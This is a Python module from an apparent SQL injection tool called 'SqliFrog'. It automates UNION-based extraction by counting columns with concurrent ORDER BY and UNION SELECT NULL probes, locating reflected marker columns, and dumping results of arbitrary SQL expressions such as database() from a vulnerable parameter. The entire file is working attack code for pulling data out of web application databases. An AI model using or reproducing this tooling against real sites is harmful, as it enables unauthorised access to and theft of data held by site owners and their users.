# SqliFrog — UNION-based extraction (empty-safe)
import asyncio

from .config import DBMS_PAYLOADS
from .context import InjectionContext
from .injector import unpack
from .utils import similarity


class Extractor:
    def __init__(self, engine, injector, baseline_text, dbms="MySQL", context=None):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.dbms = dbms
        self.payloads = DBMS_PAYLOADS[dbms]
        self.context = context or InjectionContext("single_quote")

    async def _send(self, param, payload, where):
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        return await self.engine.request(url, data=data, headers=headers)

    def _original(self, param, where):
        getter = getattr(self.injector, "original", None)
        return getter(param, where) if getter else ""

    async def column_count(self, param: str, where: str, max_cols: int = 20) -> int | None:
        if not self.baseline:
            return None

        async def test(n):
            payload = self.context.order_by(self._original(param, where), n)
            _, text, _ = await self._send(param, payload, where)
            return n, text

        results = await asyncio.gather(*[test(n) for n in range(1, max_cols + 1)])
        # ORDER BY n first errors at n = cols+1, so cols = n-1.
        # (v1.0 returned one less again: 4 columns reported as 3.)
        for n, text in results:
            if text and self._is_error(text):
                return n - 1 if n > 1 else None
        # v1.2 fallback: many apps hide SQL errors, so ORDER BY never
        # "errors" visibly. Probe UNION SELECT NULL,... instead and
        # compare against a deliberately-invalid response template.
        original = self._original(param, where)
        _, error_template, _ = await self._send(
            param, self.context.order_by(original, 999), where)

        async def probe(n):
            payload = self.context.union_select(original, ",".join(["NULL"] * n))
            _, text, _ = await self._send(param, payload, where)
            return n, text

        for n, text in await asyncio.gather(
                *[probe(n) for n in range(1, max_cols + 1)]):
            if text and not self._is_error(text) \
                    and similarity(text, error_template) < 0.95:
                return n
        return None

    def _is_error(self, text: str) -> bool:
        low = text.lower()
        return any(k in low for k in ["error", "syntax", "unknown column", "out of range"])

    async def union_markers(self, param: str, where: str, cols: int) -> list[str]:
        if not self.baseline or not cols:
            return []
        markers = [f"'FRG{i}'" for i in range(1, cols + 1)]  # quoted: bare FRG1 is a column name -> SQL error
        payload = self.context.union_select(self._original(param, where), ",".join(markers))
        _, text, _ = await self._send(param, payload, where)
        if not text:
            return []
        return [m.strip("'") for m in markers if m.strip("'") in text]

    async def dump_query(self, param: str, where: str, cols: int, query: str) -> str:
        """query is an expression, e.g. database() — placed in column 1,
        remaining columns NULL. (v1.0 built UNION SELECT SELECT ... .)"""
        if not self.baseline or not cols:
            return ""
        columns = [query] + ["NULL"] * (cols - 1)
        payload = self.context.union_select(self._original(param, where), ",".join(columns))
        _, text, _ = await self._send(param, payload, where)
        return text or ""